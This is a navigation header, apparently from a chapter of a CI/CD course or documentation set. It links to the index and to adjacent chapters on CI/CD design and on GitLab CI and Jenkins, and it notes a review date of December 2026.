[Index](../../README.md) · [← 11 CI/CD design](../11-ci-cd-design/README.md) · [13 GitLab CI and Jenkins →](../13-gitlab-jenkins/README.md)

*Last reviewed 2026-12-04. Version-specific details: see [current guidance](../../about/CURRENT-STATUS.md).*
